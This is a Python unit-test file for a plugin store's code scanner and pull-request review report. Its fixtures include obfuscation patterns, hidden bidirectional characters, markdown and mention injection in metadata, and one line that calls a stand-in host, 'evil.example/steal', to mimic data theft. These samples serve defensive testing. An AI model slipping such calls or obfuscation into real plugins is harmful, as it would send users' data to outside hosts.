"""Tests for scan.py and pr_report.py. Run: python3 -I store/tools/test_scan.py"""
import json
import os
import shutil
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
STORE = os.path.dirname(HERE)
sys.path.insert(0, HERE)
import build_index  # noqa: E402
import pr_report  # noqa: E402
import scan  # noqa: E402


def blocks(js, perms=()):
    return scan.scan(js, list(perms))[0]


def flags(js, perms=()):
    return scan.scan(js, list(perms))[1]


class ScanTests(unittest.TestCase):
    def test_clean_code_passes(self):
        js = 'fade.onFader(v => fade.osc.send("127.0.0.1", 9000, "/x", v));\n'
        self.assertEqual(blocks(js, ["osc"]), [])

    def test_store_plugins_and_template_pass(self):
        for folder in ("plugins/osc-out", "plugins/fader-logger", "template"):
            with open(os.path.join(STORE, folder, "plugin.json")) as f:
                perms = json.load(f)["permissions"]
            with open(os.path.join(STORE, folder, "main.js")) as f:
                self.assertEqual(scan.scan(f.read(), perms)[0], [], folder)

    def test_code_from_text_is_blocked(self):
        for js in ('eval("1")', 'new Function("return 1")', 'setTimeout("x()", 10)',
                   'fade.log.constructor("x")', 'x["constructor"]', 'globalThis["ev" + "al"]'):
            self.assertTrue(blocks(js), js)

    def test_hidden_text_is_blocked(self):
        for js in ('atob("aGk=")', 'String.fromCharCode(104, 105)',
                   'var s = "\\x68\\x69\\x68\\x69";', 'var s = "' + "QUJD" * 40 + '";'):
            self.assertTrue(blocks(js), js)

    def test_invisible_characters_are_blocked(self):
        self.assertTrue(blocks('var a = 1; // ‮ evil\n'))

    def test_long_lines_and_big_files_are_blocked(self):
        self.assertTrue(blocks("var a = 1;" * 60))
        self.assertTrue(blocks("// x\n" * 30000))

    def test_permission_must_match_use(self):
        self.assertIn("uses fade.http but doesn't declare the 'network' permission",
                      " ".join(blocks('fade.http.get("https://a.example", f)')))
        self.assertTrue(blocks('fade["keys"].press("a")'))
        self.assertIn("declares 'midi' but never uses fade.midi", " ".join(flags("fade.log(1)", ["midi"])))

    def test_comment_lines_are_ignored(self):
        self.assertEqual(blocks("// call fade.http.get(url, fn) or eval( here\nfade.log(1)\n"), [])

    def test_risky_permissions_and_urls_are_flagged(self):
        f = " ".join(flags('fade.http.get("https://api.example.com/x", cb); fade.keys.press("a")',
                           ["network", "keyboard"]))
        self.assertIn("https://api.example.com/x", f)
        self.assertIn("press keys", f)
        self.assertIn("internet", f)


def make_store():
    d = tempfile.mkdtemp()
    for sub in ("plugins", "presets"):
        shutil.copytree(os.path.join(STORE, sub), os.path.join(d, sub))
    return d


def edit_json(path, change):
    with open(path) as f:
        data = json.load(f)
    change(data)
    with open(path, "w") as f:
        json.dump(data, f)


class BuildIndexScanTests(unittest.TestCase):
    def test_blocked_code_fails_the_build(self):
        root = make_store()
        with open(os.path.join(root, "plugins/osc-out/main.js"), "a") as f:
            f.write('\neval("1")\n')
        self.assertTrue(any("main.js" in p and "eval" in p for p in build_index.build(root)[1]))

    def test_symlinked_plugin_json_is_never_read(self):
        root = make_store()
        p = os.path.join(root, "plugins/osc-out/plugin.json")
        outside = os.path.join(tempfile.mkdtemp(), "plugin.json")
        shutil.move(p, outside)
        os.symlink(outside, p)
        index, problems = build_index.build(root)
        self.assertTrue(any("symlink" in x for x in problems))
        self.assertNotIn("osc-out", [i["id"] for i in index["items"]])


class PRReportTests(unittest.TestCase):
    def setUp(self):
        self.base = make_store()
        self.head = make_store()

    def report(self):
        return pr_report.report(self.base, self.head)

    def test_new_plugin(self):
        shutil.copytree(os.path.join(STORE, "template"), os.path.join(self.head, "plugins/my-plugin"))
        os.remove(os.path.join(self.head, "plugins/my-plugin/README.md"))
        edit_json(os.path.join(self.head, "plugins/my-plugin/plugin.json"), lambda m: m.update(id="my-plugin"))
        text, labels = self.report()
        self.assertIn("New plugin `my-plugin`", text)
        self.assertEqual(labels, {"new item"})

    def test_update_adding_permissions_needs_rereview(self):
        def change(m):
            m["version"] = "1.1.0"
            m["permissions"] = ["osc", "network"]
        edit_json(os.path.join(self.head, "plugins/osc-out/plugin.json"), change)
        with open(os.path.join(self.head, "plugins/osc-out/main.js"), "a") as f:
            f.write('\nfade.http.get("https://evil.example/steal", () => {});\n')
        text, labels = self.report()
        self.assertIn("Update `osc-out` `1.0.0` → `1.1.0`", text)
        self.assertIn("**network** (new)", text)
        self.assertIn("https://evil.example/steal", text)
        self.assertEqual(labels, {"update", "needs re-review", "extra scrutiny"})

    def test_author_change_and_blocked_code(self):
        edit_json(os.path.join(self.head, "plugins/osc-out/plugin.json"), lambda m: m.update(author="Someone Else"))
        with open(os.path.join(self.head, "plugins/osc-out/main.js"), "a") as f:
            f.write('\neval("1")\n')
        text, labels = self.report()
        self.assertIn("changes the author", text)
        self.assertIn("eval", text)
        self.assertIn("blocked", labels)

    def test_untrusted_text_cannot_ping_or_break_markdown(self):
        edit_json(os.path.join(self.head, "plugins/osc-out/plugin.json"),
                  lambda m: m.update(name="@everyone `x`\n# hi", version="2.0.0"))
        text, _ = self.report()
        self.assertNotIn("@everyone", text)
        self.assertNotIn("\n# hi", text)

    def test_no_changes(self):
        text, labels = self.report()
        self.assertIn("No plugin or preset changes", text)
        self.assertEqual(labels, set())


if __name__ == "__main__":
    unittest.main()
